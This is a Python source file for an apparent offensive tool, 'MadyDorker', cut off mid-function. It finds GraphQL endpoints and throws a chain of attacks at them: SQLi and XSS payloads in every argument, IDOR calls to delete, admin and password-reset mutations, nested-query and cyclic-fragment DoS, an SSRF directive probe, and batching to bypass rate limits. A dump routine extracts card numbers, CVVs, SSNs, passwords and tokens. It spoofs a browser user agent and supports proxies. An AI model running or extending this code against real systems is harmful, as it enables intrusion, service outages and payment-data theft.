"""
MadyDorker v7.7 — GraphQL Injection Scanner v2.0

Tests for:
- Introspection enabled (full schema dump)
- GraphQL injection in query arguments
- Batch query abuse (100 queries in one request)
- Field suggestion abuse (info leak)
- Mutation brute-force (create admin, reset password)
- Nested query DoS detection
- Authorization bypass via direct object reference
- v2.0: Auto-dump sensitive types (card/SSN/password fields)
- v2.0: Subscription DoS probe (WebSocket flood)
- v2.0: Severity classification
"""

import asyncio
import aiohttp
import json
import logging
import re
from dataclasses import dataclass, field
from typing import List, Optional, Dict
from urllib.parse import urlparse, urljoin

logger = logging.getLogger("madydorker.graphql")


@dataclass
class GraphQLResult:
    url: str
    vulnerable: bool = False
    technique: str = ""
    confidence: float = 0.0
    details: str = ""
    schema_data: dict = field(default_factory=dict)
    sensitive_types: List[str] = field(default_factory=list)
    severity: str = ""
    data_dumped: List[str] = field(default_factory=list)


# GraphQL endpoints to probe
GRAPHQL_PATHS = [
    "/graphql",
    "/graphql/v1",
    "/api/graphql",
    "/gql",
    "/query",
    "/api/v1/graphql",
    "/graphql/api",
    "/v1/graphql",
    "/v2/graphql",
]

# Introspection query (full schema)
INTROSPECTION_QUERY = {
    "query": """
    query IntrospectionQuery {
      __schema {
        queryType { name }
        mutationType { name }
        types {
          name
          kind
          fields {
            name
            type { name kind ofType { name kind } }
            args { name type { name kind } }
          }
        }
      }
    }
    """
}

# Sensitive type/field names to look for in schema
SENSITIVE_NAMES = {
    "card", "credit_card", "creditCard", "payment", "billing",
    "password", "secret", "token", "api_key", "apiKey",
    "ssn", "social_security", "cvv", "cvc", "pan",
    "stripe", "braintree", "paypal", "admin", "role",
    "privateKey", "private_key", "accessToken", "access_token",
    "refreshToken", "refresh_token", "jwt", "auth",
}

# Field names that indicate card-like data
CARD_FIELD_NAMES = {
    "cardNumber", "card_number", "ccNumber", "cc_number",
    "pan", "primaryAccountNumber", "fullCardNumber",
    "cvv", "cvc", "cvv2", "securityCode",
    "expiryDate", "expiry_date", "expMonth", "expYear",
    "cardholderName", "cardholder", "nameOnCard",
}


class GraphQLScanner:
    """GraphQL vulnerability and misconfiguration scanner."""

    def __init__(self, timeout: int = 15, max_concurrent: int = 10,
                 user_agent: str = None, proxy: str = None):
        self.timeout = timeout
        self.semaphore = asyncio.Semaphore(max_concurrent)
        self.user_agent = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"
        )
        self.proxy = proxy

    async def scan(self, url: str, session: aiohttp.ClientSession,
                   waf_name: str = None) -> List[GraphQLResult]:
        """Run all GraphQL tests. Auto-discovers GraphQL endpoints."""
        self._waf_name = waf_name  # v7.8: WAF-aware routing (stored for logging)
        results = []
        
        # Step 1: Find GraphQL endpoint
        gql_url = await self._find_endpoint(url, session)
        if not gql_url:
            return results

        # Step 2: Test introspection
        schema_data = None
        intro_result = await self._test_introspection(gql_url, session)
        if intro_result:
            results.append(intro_result)
            schema_data = intro_result.schema_data

        # Step 3: Test batch query abuse
        batch_result = await self._test_batch_queries(gql_url, session)
        if batch_result:
            results.append(batch_result)

        # Step 4: Test field suggestion abuse
        suggest_result = await self._test_field_suggestions(gql_url, session)
        if suggest_result:
            results.append(suggest_result)

        # Step 5: Test query argument injection
        inject_result = await self._test_query_injection(gql_url, session)
        if inject_result:
            results.append(inject_result)

        # Step 6: v5.0 — Schema-aware per-field injection testing
        if schema_data:
            field_results = await self._test_per_field_injection(
                gql_url, session, schema_data
            )
            results.extend(field_results)

        # Step 7: v5.0 — Mutation IDOR testing
        if schema_data and schema_data.get("mutations"):
            mutation_results = await self._test_mutation_idor(
                gql_url, session, schema_data
            )
            results.extend(mutation_results)

        # Step 8: v5.0 — Nested query DoS detection
        dos_result = await self._test_nested_dos(gql_url, session, schema_data)
        if dos_result:
            results.append(dos_result)

        # Step 9: Persisted query / APQ abuse
        apq_result = await self._test_apq_abuse(gql_url, session)
        if apq_result:
            results.append(apq_result)

        # Step 10: Directive injection
        directive_result = await self._test_directive_injection(gql_url, session)
        if directive_result:
            results.append(directive_result)

        # Step 11: Field-by-field introspection (when full introspection disabled)
        if not schema_data:
            partial_result = await self._test_partial_introspection(gql_url, session)
            if partial_result:
                results.append(partial_result)

        # Step 12: Alias-based batching (bypasses array-batch limits)
        alias_result = await self._test_alias_batching(gql_url, session)
        if alias_result:
            results.append(alias_result)

        # Step 13: Fragment spread cycle (infinite loop DoS)
        cycle_result = await self._test_fragment_cycle(gql_url, session)
        if cycle_result:
            results.append(cycle_result)

        # Step 14 (v2.0): Auto-dump sensitive types
        if schema_data and intro_result and intro_result.sensitive_types:
            dump_results = await self.dump_sensitive_types(gql_url, session, schema_data)
            results.extend(dump_results)

        # Step 15 (v2.0): Subscription DoS probe
        sub_result = await self._test_subscription_dos(gql_url, session)
        if sub_result:
            results.append(sub_result)

        # v2.0: Classify severity on all results
        for r in results:
            if not r.severity:
                r.severity = self.classify_severity(r)

        return results

    async def _find_endpoint(self, url: str, session: aiohttp.ClientSession) -> Optional[str]:
        """Auto-discover GraphQL endpoint (POST and GET)."""
        parsed = urlparse(url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        # Check if URL itself is a GraphQL endpoint
        if any(p in parsed.path.lower() for p in ("/graphql", "/gql", "/query")):
            return url

        # Probe common paths with POST first, fall back to GET
        for path in GRAPHQL_PATHS:
            probe_url = urljoin(base, path)
            try:
                query = {"query": "{ __typename }"}
                # POST probe
                async with self.semaphore:
                    async with session.post(
                        probe_url,
                        json=query,
                        headers={
                            "User-Agent": self.user_agent,
                            "Content-Type": "application/json",
                        },
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=5)
                    ) as resp:
                        if resp.status in (200, 400):
                            body = await resp.text(errors="ignore")
                            if '"data"' in body or '"errors"' in body:
                                logger.info(f"[GraphQL] Found endpoint (POST): {probe_url}")
                                return probe_url
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                pass

            try:
                # GET probe — some endpoints only accept GET with query param
                from urllib.parse import urlencode as _ue
                get_url = f"{probe_url}?{_ue({'query': '{ __typename }'})}"
                async with self.semaphore:
                    async with session.get(
                        get_url,
                        headers={"User-Agent": self.user_agent},
                        ssl=False, allow_redirects=True, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=5)
                    ) as resp:
                        if resp.status in (200, 400):
                            body = await resp.text(errors="ignore")
                            if '"data"' in body or '"errors"' in body:
                                logger.info(f"[GraphQL] Found endpoint (GET): {probe_url}")
                                return probe_url
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                continue

        return None

    async def _send_gql(self, url: str, session: aiohttp.ClientSession,
                         query_data: dict) -> Optional[dict]:
        """Send GraphQL query, return parsed JSON response (including error responses)."""
        headers = {
            "User-Agent": self.user_agent,
            "Content-Type": "application/json",
            "Accept": "application/json",
        }
        try:
            async with self.semaphore:
                async with session.post(
                    url, json=query_data, headers=headers,
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    # Accept 200 and 400 (GraphQL often returns 400 with useful error data)
                    if resp.status in (200, 400):
                        return await resp.json(content_type=None)
        except Exception as e:
            logger.debug(f"GraphQL request error: {e}")
        return None

    async def _test_introspection(self, url: str,
                                   session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if introspection is enabled — reveals full API schema."""
        data = await self._send_gql(url, session, INTROSPECTION_QUERY)
        if not data or "data" not in data:
            return None

        schema = data.get("data", {}).get("__schema", {})
        if not schema:
            return None

        types = schema.get("types", [])
        if not types:
            return None

        # Analyze schema for sensitive types/fields
        sensitive_found = []
        card_fields_found = []
        mutation_names = []

        for t in types:
            name = t.get("name", "")
            if name.startswith("__"):
                continue  # Skip introspection types
            
            # Check type name
            name_lower = name.lower()
            for sensitive in SENSITIVE_NAMES:
                if sensitive.lower() in name_lower:
                    sensitive_found.append(name)
                    break

            # Check field names
            for f in (t.get("fields") or []):
                fname = f.get("name", "")
                fname_lower = fname.lower()
                for sensitive in SENSITIVE_NAMES:
                    if sensitive.lower() in fname_lower:
                        sensitive_found.append(f"{name}.{fname}")
                        break
                if fname in CARD_FIELD_NAMES or fname_lower in {s.lower() for s in CARD_FIELD_NAMES}:
                    card_fields_found.append(f"{name}.{fname}")

        # Check mutations
        mutation_type = schema.get("mutationType", {})
        if mutation_type:
            for t in types:
                if t.get("name") == mutation_type.get("name"):
                    for f in (t.get("fields") or []):
                        mutation_names.append(f.get("name", ""))

        result = GraphQLResult(
            url=url,
            vulnerable=True,
            technique="GraphQL introspection enabled",
            confidence=0.90 if sensitive_found else 0.70,
            details=(
                f"Schema: {len(types)} types, "
                f"{len(sensitive_found)} sensitive fields, "
                f"{len(card_fields_found)} card-related fields, "
                f"{len(mutation_names)} mutations"
            ),
            schema_data={
                "types_count": len(types),
                "mutations": mutation_names[:20],
                "type_names": [t.get("name") for t in types if not t.get("name", "").startswith("__")][:50],
            },
            sensitive_types=sensitive_found[:50],
        )

        if card_fields_found:
            result.confidence = 0.95
            result.details += f" | ⚠️ CARD FIELDS: {', '.join(card_fields_found[:10])}"

        return result

    async def _test_batch_queries(self, url: str,
                                   session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if server accepts batch queries (DoS/brute-force vector)."""
        batch = [
            {"query": "{ __typename }"} for _ in range(10)
        ]

        try:
            async with self.semaphore:
                async with session.post(
                    url,
                    json=batch,
                    headers={
                        "User-Agent": self.user_agent,
                        "Content-Type": "application/json",
                    },
                    ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    if resp.status == 200:
                        body = await resp.json(content_type=None)
                        if isinstance(body, list) and len(body) >= 5:
                            return GraphQLResult(
                                url=url,
                                vulnerable=True,
                                technique="GraphQL batch query abuse",
                                confidence=0.75,
                                details=f"Server accepts batch of {len(body)} queries — "
                                        f"brute-force and DoS vector",
                            )
        except Exception as _exc:
            logger.debug(f"Suppressed Exception: {_exc}")
            pass

        return None

    async def _test_field_suggestions(self, url: str,
                                       session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test if server leaks field names via suggestions in error messages."""
        # Send query with intentionally wrong field name close to sensitive ones
        probe_queries = [
            {"query": '{ user { passwor } }'},
            {"query": '{ users { creditCar } }'},
            {"query": '{ payment { cardNumbe } }'},
            {"query": '{ admin { secre } }'},
        ]

        suggestions_found = []
        for q in probe_queries:
            data = await self._send_gql(url, session, q)
            if data and "errors" in data:
                for err in data["errors"]:
                    msg = err.get("message", "")
                    # GraphQL servers often suggest: "Did you mean 'password'?"
                    suggest_match = re.findall(
                        r"[Dd]id you mean ['\"]?(\w+)['\"]?", msg
                    )
                    if suggest_match:
                        suggestions_found.extend(suggest_match)
                    # Also check for "Cannot query field ... on type ..."
                    field_match = re.findall(
                        r"Cannot query field ['\"]?(\w+)['\"]? on type ['\"]?(\w+)['\"]?",
                        msg
                    )
                    if field_match:
                        for field_name, type_name in field_match:
                            suggestions_found.append(f"{type_name}.{field_name}")

        if suggestions_found:
            return GraphQLResult(
                url=url,
                vulnerable=True,
                technique="GraphQL field suggestion leak",
                confidence=0.65,
                details=f"Suggestions revealed: {', '.join(set(suggestions_found)[:10])}",
            )

        return None

    async def _test_query_injection(self, url: str,
                                     session: aiohttp.ClientSession) -> Optional[GraphQLResult]:
        """Test for injection in GraphQL query arguments."""
        injection_queries = [
            # SQLi in argument
            {
                "query": '{ user(id: "1\' OR \'1\'=\'1") { id } }',
                "detect": ["sql", "syntax", "mysql", "postgresql", "error"],
            },
            # NoSQL injection
            {
                "query": '{ user(id: {"$ne": null}) { id } }',
                "detect": ["mongo", "bson", "operator"],
            },
            # IDOR — try fetching user 1 (admin)
            {
                "query": '{ user(id: 1) { id email role } }',
                "detect": ["admin", "root", "superuser"],
            },
        ]

        for inj in injection_queries:
            data = await self._send_gql(url, session, {"query": inj["query"]})
            if data:
                body_str = json.dumps(data).lower()
                for keyword in inj["detect"]:
                    if keyword in body_str:
                        return GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique="GraphQL query argument injection",
                            confidence=0.70,
                            details=f"Keyword '{keyword}' in response to: {inj['query'][:80]}",
                        )

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: SCHEMA-AWARE PER-FIELD INJECTION
    # ═══════════════════════════════════════════════════════════════

    def _build_query_for_type(self, type_name: str, schema_types: list,
                               arg_value: str = "1", depth: int = 0) -> Optional[str]:
        """Build a GraphQL query string for a given type from introspection data."""
        if depth > 2:
            return None
        for t in schema_types:
            if t.get("name") != type_name:
                continue
            fields = t.get("fields") or []
            if not fields:
                return None
            # Pick scalar fields (non-object)
            scalar_fields = []
            for f in fields[:10]:  # Limit fields
                ftype = f.get("type", {})
                kind = ftype.get("kind", "")
                inner = ftype.get("ofType", {}) or {}
                if kind in ("SCALAR", "ENUM") or inner.get("kind") in ("SCALAR", "ENUM"):
                    scalar_fields.append(f["name"])
            if not scalar_fields:
                scalar_fields = [fields[0]["name"]]
            return " ".join(scalar_fields)
        return None

    async def _test_per_field_injection(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict
    ) -> List[GraphQLResult]:
        """Schema-aware per-field injection testing.
        
        Uses introspection data to generate targeted queries with SQLi/XSS
        payloads in each argument of each query/mutation field.
        """
        results = []

        # Get the full schema from a fresh introspection (we need args)
        data = await self._send_gql(url, session, INTROSPECTION_QUERY)
        if not data or "data" not in data:
            return results

        schema = data.get("data", {}).get("__schema", {})
        types = schema.get("types", [])
        query_type_name = (schema.get("queryType") or {}).get("name", "Query")

        # Find the Query type
        query_type = None
        for t in types:
            if t.get("name") == query_type_name:
                query_type = t
                break

        if not query_type:
            return results

        sqli_payloads = [
            "1' OR '1'='1",
            "1 UNION SELECT null--",
            '" OR 1=1--',
        ]
        xss_payloads = [
            '<script>alert(1)</script>',
            '"><img src=x onerror=alert(1)>',
        ]
        injection_payloads = sqli_payloads + xss_payloads

        tested = 0
        for field_def in (query_type.get("fields") or []):
            if tested >= 15:  # Limit per-field tests
                break
            fname = field_def.get("name", "")
            if fname.startswith("__"):
                continue

            args = field_def.get("args") or []
            if not args:
                continue

            # Build return fields
            ftype = field_def.get("type", {})
            type_name = (ftype.get("name") or
                         (ftype.get("ofType") or {}).get("name") or "")
            return_fields = self._build_query_for_type(type_name, types)
            if not return_fields:
                return_fields = "id"  # Fallback

            for arg in args[:3]:
                arg_name = arg.get("name", "")
                arg_type = (arg.get("type") or {}).get("name", "String")
                
                if arg_type in ("Int", "Float", "Boolean"):
                    continue  # Skip non-string args for injection

                for payload in injection_payloads:
                    query = f'{{ {fname}({arg_name}: "{payload}") {{ {return_fields} }} }}'
                    resp = await self._send_gql(url, session, {"query": query})
                    if resp:
                        body_str = json.dumps(resp).lower()
                        # Check for SQLi indicators
                        sqli_indicators = [
                            "syntax error", "mysql", "postgresql", "sqlite",
                            "ora-", "unclosed quotation", "sql",
                        ]
                        xss_indicators = [
                            "<script>", "onerror=", "alert(1)",
                        ]
                        for indicator in sqli_indicators:
                            if indicator in body_str:
                                results.append(GraphQLResult(
                                    url=url,
                                    vulnerable=True,
                                    technique=f"GraphQL per-field SQLi ({fname}.{arg_name})",
                                    confidence=0.80,
                                    details=f"SQLi indicator '{indicator}' in {fname}({arg_name})",
                                ))
                                tested = 999  # Stop testing
                                break
                        for indicator in xss_indicators:
                            if indicator in body_str:
                                results.append(GraphQLResult(
                                    url=url,
                                    vulnerable=True,
                                    technique=f"GraphQL per-field XSS ({fname}.{arg_name})",
                                    confidence=0.75,
                                    details=f"XSS reflected in {fname}({arg_name})",
                                ))
                                break
                    tested += 1

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: MUTATION IDOR TESTING
    # ═══════════════════════════════════════════════════════════════

    async def _test_mutation_idor(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict
    ) -> List[GraphQLResult]:
        """Test mutations for IDOR (Insecure Direct Object Reference).
        
        Attempts to call mutations that modify other users' data using
        guessable IDs, and checks if authorization is properly enforced.
        """
        results = []
        mutations = schema_data.get("mutations", [])
        if not mutations:
            return results

        # Dangerous mutation patterns
        dangerous_patterns = [
            (r"delete|remove|destroy", "destructive"),
            (r"update|edit|modify|change", "modification"),
            (r"create|add|new|register", "creation"),
            (r"admin|promote|role|permission|grant", "privilege_escalation"),
            (r"password|reset|token|secret", "credential"),
        ]

        tested = 0
        for mutation_name in mutations[:20]:
            if tested >= 10:
                break

            # Check if mutation matches dangerous patterns
            category = None
            for pattern, cat in dangerous_patterns:
                if re.search(pattern, mutation_name, re.I):
                    category = cat
                    break

            if not category:
                continue

            # Try calling mutation with IDOR payloads
            idor_payloads = [
                # Try to modify user 1 (often admin)
                f'mutation {{ {mutation_name}(id: 1) {{ id }} }}',
                f'mutation {{ {mutation_name}(userId: 1) {{ id }} }}',
                f'mutation {{ {mutation_name}(input: {{id: 1}}) {{ id }} }}',
                # Try numeric IDOR
                f'mutation {{ {mutation_name}(id: "1") {{ id }} }}',
            ]

            for payload in idor_payloads:
                resp = await self._send_gql(url, session, {"query": payload})
                if resp:
                    body_str = json.dumps(resp)
                    has_data = resp.get("data") and resp["data"].get(mutation_name)
                    has_no_auth_error = not any(
                        kw in body_str.lower()
                        for kw in ["unauthorized", "forbidden", "not allowed",
                                   "permission denied", "access denied", "authentication"]
                    )
                    
                    if has_data and has_no_auth_error:
                        results.append(GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique=f"GraphQL mutation IDOR ({category})",
                            confidence=0.75,
                            details=f"Mutation '{mutation_name}' accepted IDOR payload without auth error",
                        ))
                        break  # One IDOR per mutation is enough

                tested += 1

        return results

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: NESTED QUERY DoS DETECTION
    # ═══════════════════════════════════════════════════════════════

    async def _test_nested_dos(
        self, url: str, session: aiohttp.ClientSession, schema_data: Optional[dict]
    ) -> Optional[GraphQLResult]:
        """Test for nested/recursive query DoS vulnerability.
        
        Many GraphQL APIs allow deeply nested queries that cause
        exponential resource consumption (e.g., user→friends→friends→...).
        """
        # Try to find recursive type relationships from schema
        recursive_fields = []
        if schema_data:
            type_names = set(schema_data.get("type_names", []))
            # Common recursive patterns
            recursive_candidates = [
                ("User", "friends"),
                ("User", "followers"),
                ("User", "following"),
                ("Post", "comments"),
                ("Comment", "replies"),
                ("Category", "children"),
                ("Node", "children"),
                ("Organization", "members"),
                ("Team", "members"),
            ]
            for type_name, field_name in recursive_candidates:
                if type_name in type_names:
                    recursive_fields.append((type_name, field_name))

        # Fallback: try common nested patterns even without schema
        if not recursive_fields:
            recursive_fields = [
                ("User", "friends"),
                ("User", "followers"),
                ("Post", "comments"),
            ]

        # Build deeply nested query (depth 7)
        for type_name, field_name in recursive_fields[:3]:
            # Build nested query: { users { friends { friends { friends { ... } } } } }
            query_root = type_name.lower() + "s"
            inner = "id"
            for _ in range(7):
                inner = f"{field_name} {{ {inner} }}"
            query = f"{{ {query_root} {{ {inner} }} }}"

            try:
                import time as _time
                start = _time.monotonic()
                resp = await self._send_gql(url, session, {"query": query})
                elapsed = _time.monotonic() - start

                if resp:
                    body_str = json.dumps(resp).lower()
                    
                    # Check for DoS indicators
                    if elapsed > 5.0:
                        return GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique="GraphQL nested query DoS",
                            confidence=0.80,
                            details=f"Nested depth-7 query took {elapsed:.1f}s — DoS vector",
                        )
                    
                    # Check for depth limit error (good — means protection exists)
                    depth_limited = any(
                        kw in body_str
                        for kw in ["depth", "complexity", "too many", "max depth",
                                   "query is too complex", "exceeds maximum"]
                    )
                    if depth_limited:
                        continue  # Protected, try next pattern

                    # If query executed successfully with data, it's vulnerable
                    if resp.get("data") and not resp.get("errors"):
                        return GraphQLResult(
                            url=url,
                            vulnerable=True,
                            technique="GraphQL nested query DoS",
                            confidence=0.70,
                            details=f"Depth-7 nested query accepted (no depth limit)",
                        )
            except asyncio.TimeoutError:
                # Timeout itself may indicate DoS worked
                return GraphQLResult(
                    url=url,
                    vulnerable=True,
                    technique="GraphQL nested query DoS",
                    confidence=0.75,
                    details="Deeply nested query caused timeout — DoS vector confirmed",
                )
            except Exception as e:
                logger.debug(f"Nested DoS test error: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: PERSISTED QUERY / APQ ABUSE
    # ═══════════════════════════════════════════════════════════════

    async def _test_apq_abuse(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Test Automatic Persisted Queries (APQ) for cache poisoning / query smuggling.
        
        APQ allows clients to register queries by hash. If the server
        supports APQ without allowlisting, attackers can register arbitrary
        queries and invoke them by hash.
        """
        import hashlib as _hl

        # Step 1: Check if APQ is supported by sending a hash-only request
        test_query = "{ __typename }"
        query_hash = _hl.sha256(test_query.encode()).hexdigest()

        # APQ probe: send hash without query
        apq_probe = {
            "extensions": {
                "persistedQuery": {
                    "version": 1,
                    "sha256Hash": query_hash,
                }
            }
        }
        resp = await self._send_gql(url, session, apq_probe)
        if not resp:
            return None

        errors = resp.get("errors", [])
        # If server responds with "PersistedQueryNotFound", APQ is supported
        apq_supported = any(
            "PersistedQueryNotFound" in (e.get("message", "") + e.get("extensions", {}).get("code", ""))
            for e in errors
        )

        if not apq_supported:
            # Also check if query was already cached and returned data
            if resp.get("data"):
                apq_supported = True

        if not apq_supported:
            return None

        # Step 2: Register the query (send hash + query)
        register = {
            "query": test_query,
            "extensions": {
                "persistedQuery": {
                    "version": 1,
                    "sha256Hash": query_hash,
                }
            }
        }
        resp2 = await self._send_gql(url, session, register)
        if resp2 and resp2.get("data"):
            # Step 3: Verify the hash works alone now
            resp3 = await self._send_gql(url, session, apq_probe)
            if resp3 and resp3.get("data"):
                return GraphQLResult(
                    url=url, vulnerable=True,
                    technique="GraphQL APQ abuse (no allowlist)",
                    confidence=0.75,
                    details="Automatic Persisted Queries accepted without allowlist — "
                            "attackers can register and cache arbitrary queries",
                )

        # Even if registration failed, APQ support is info-worthy
        return GraphQLResult(
            url=url, vulnerable=True,
            technique="GraphQL APQ supported",
            confidence=0.40,
            details="APQ is enabled — check if query allowlisting is enforced",
        )

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: DIRECTIVE INJECTION
    # ═══════════════════════════════════════════════════════════════

    async def _test_directive_injection(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Test for directive injection / directive overloading.
        
        Some GraphQL implementations allow custom directives that can
        be abused: @skip, @include for authorization bypass, @deprecated
        for info leak, or custom directives for SSRF/code execution.
        """
        directive_queries = [
            # Authorization bypass via @skip/@include
            {
                "query": '{ __typename @skip(if: false) }',
                "desc": "@skip directive",
            },
            # Try to override auth directives
            {
                "query": '{ user(id: 1) @include(if: true) { id email role } }',
                "desc": "@include auth bypass",
            },
            # Fetch deprecated fields (info leak)
            {
                "query": """
                { __type(name: "User") { 
                    fields(includeDeprecated: true) { 
                        name isDeprecated deprecationReason 
                    } 
                } }
                """,
                "desc": "deprecated field enumeration",
            },
            # Custom directive probe
            {
                "query": '{ __typename @rest(url: "http://127.0.0.1/admin") }',
                "desc": "@rest SSRF directive",
            },
        ]

        for dq in directive_queries:
            resp = await self._send_gql(url, session, {"query": dq["query"]})
            if not resp:
                continue

            has_data = resp.get("data") is not None
            errors = resp.get("errors", [])

            # Deprecated field enumeration success
            if "deprecated" in dq["desc"] and has_data:
                type_data = (resp.get("data") or {}).get("__type", {})
                fields = type_data.get("fields", [])
                deprecated = [f for f in fields if f.get("isDeprecated")]
                if deprecated:
                    names = [f["name"] for f in deprecated[:5]]
                    return GraphQLResult(
                        url=url, vulnerable=True,
                        technique="GraphQL deprecated field enumeration",
                        confidence=0.60,
                        details=f"Deprecated fields found: {', '.join(names)}",
                    )

            # Custom directive accepted (no unknown directive error)
            if "@rest" in dq["desc"] and has_data:
                if not any("unknown directive" in e.get("message", "").lower() for e in errors):
                    return GraphQLResult(
                        url=url, vulnerable=True,
                        technique="GraphQL custom directive injection",
                        confidence=0.70,
                        details=f"Custom {dq['desc']} was processed by the server",
                    )

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v5.0 ENHANCED: FIELD-BY-FIELD INTROSPECTION
    # ═══════════════════════════════════════════════════════════════

    async def _test_partial_introspection(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Field-by-field introspection when full introspection is disabled.
        
        Even when __schema query is blocked, individual __type queries
        may still work, leaking type info one at a time.
        """
        common_types = [
            "Query", "Mutation", "User", "Admin", "Account",
            "Payment", "Order", "Product", "Token", "Session",
        ]

        leaked_types = []
        for type_name in common_types:
            query = {
                "query": f'{{ __type(name: "{type_name}") {{ name kind fields {{ name type {{ name }} }} }} }}'
            }
            resp = await self._send_gql(url, session, query)
            if resp and resp.get("data", {}).get("__type"):
                type_info = resp["data"]["__type"]
                fields = [f.get("name") for f in (type_info.get("fields") or [])]
                leaked_types.append(f"{type_name}: {', '.join(fields[:5])}")

        if leaked_types:
            return GraphQLResult(
                url=url, vulnerable=True,
                technique="GraphQL partial introspection (per-type)",
                confidence=0.70,
                details=f"__type queries succeed despite introspection block: {'; '.join(leaked_types[:5])}",
                sensitive_types=[t.split(":")[0] for t in leaked_types],
            )

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v7.3: ALIAS-BASED BATCHING ATTACK
    # ═══════════════════════════════════════════════════════════════

    async def _test_alias_batching(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Test alias-based batching which bypasses array-batch query limits.

        Instead of [{query1}, {query2}] (array batching), uses:
        { a1: __typename  a2: __typename ... a50: __typename }
        Many rate-limiters and batch-query limits only block array batching.
        """
        # Build alias query with 50 aliases
        aliases = " ".join(f"a{i}: __typename" for i in range(50))
        query = {"query": f"{{ {aliases} }}"}

        try:
            data = await self._send_gql(url, session, query)
            if data and "data" in data:
                alias_count = len(data["data"])
                if alias_count >= 25:
                    return GraphQLResult(
                        url=url, vulnerable=True,
                        technique="GraphQL alias-based batching (rate-limit bypass)",
                        confidence=0.80,
                        details=f"Server executed {alias_count} aliased operations in single request "
                                f"— bypasses array-batch limits for brute-force attacks",
                    )
        except Exception as e:
            logger.debug(f"Alias batching test error: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v7.3: FRAGMENT SPREAD CYCLE (DoS)
    # ═══════════════════════════════════════════════════════════════

    async def _test_fragment_cycle(
        self, url: str, session: aiohttp.ClientSession,
    ) -> Optional[GraphQLResult]:
        """Test if server is vulnerable to fragment spread cycles.

        Circular fragment references can cause infinite loops in poorly
        implemented GraphQL servers:
        { ...A } fragment A on Query { ...B } fragment B on Query { ...A }
        """
        import time as _time

        cycle_query = {
            "query": """
                query CycleTest {
                    ...FragA
                }
                fragment FragA on Query {
                    __typename
                    ...FragB
                }
                fragment FragB on Query {
                    __typename
                    ...FragA
                }
            """
        }

        try:
            t0 = _time.monotonic()
            data = await self._send_gql(url, session, cycle_query)
            elapsed = _time.monotonic() - t0

            if data:
                errors = data.get("errors", [])
                # If server catches cycle → returns error quickly (good)
                # If it hangs or takes very long → vulnerable to DoS
                if elapsed > 5.0:
                    return GraphQLResult(
                        url=url, vulnerable=True,
                        technique="GraphQL fragment cycle DoS",
                        confidence=0.80,
                        details=f"Cyclic fragment query took {elapsed:.1f}s — "
                                f"server may be vulnerable to infinite-loop DoS",
                    )
                # If no error and data returned → cycle wasn't detected
                if not errors and data.get("data"):
                    return GraphQLResult(
                        url=url, vulnerable=True,
                        technique="GraphQL fragment cycle not blocked",
                        confidence=0.65,
                        details="Cyclic fragment references processed without error",
                    )
        except asyncio.TimeoutError:
            return GraphQLResult(
                url=url, vulnerable=True,
                technique="GraphQL fragment cycle DoS (timeout)",
                confidence=0.85,
                details="Cyclic fragment query caused request timeout — server DoS confirmed",
            )
        except Exception as e:
            logger.debug(f"Fragment cycle test error: {e}")

        return None

    # ═══════════════════════════════════════════════════════════════
    #   v2.0: AUTO-DUMP SENSITIVE TYPES
    # ═══════════════════════════════════════════════════════════════

    async def dump_sensitive_types(
        self, url: str, session: aiohttp.ClientSession, schema_data: dict,
    ) -> List[GraphQLResult]:
        """Auto-query sensitive types discovered via introspection.

        When introspection reveals types/fields matching card, SSN,
        password, token, or secret patterns, build targeted queries
        and attempt to extract actual data.
        """
        results: List[GraphQLResult] = []

        # We need a fresh introspection for field-level detail
        data = await self._send_gql(url, session, INTROSPECTION_QUERY)
        if not data or "data" not in data:
            return results

        schema = data.get("data", {}).get("__schema", {})
        types = schema.get("types", [])
        query_type_name = (schema.get("queryType") or {}).get("name", "Query")

        # Find the Query type to get root-level fields
        query_type = None
        for t in types:
            if t.get("name") == query_type_name:
                query_type = t
                break
        if not query_type:
            return results

        # Build a map of type_name → fields for lookup
        type_map: Dict[str, list] = {}
        sensitive_type_names: set = set()
        for t in types:
            tname = t.get("name", "")
            if tname.startswith("__"):
                continue
            fields = t.get("fields") or []
            type_map[tname] = fields
            # Check if this type has sensitive fields
            for f in fields:
                fname = f.get("name", "").lower()
                if any(s.lower() in fname for s in SENSITIVE_NAMES) or \
                   f.get("name", "") in CARD_FIELD_NAMES:
                    sensitive_type_names.add(tname)

        if not sensitive_type_names:
            return results

        # Find root query fields that return sensitive types
        dumped_data: List[str] = []
        for qfield in (query_type.get("fields") or []):
            qname = qfield.get("name", "")
            ftype = qfield.get("type", {})
            # Unwrap NON_NULL and LIST wrappers
            resolved = ftype
            for _ in range(3):
                inner = resolved.get("ofType")
                if inner:
                    resolved = inner
                else:
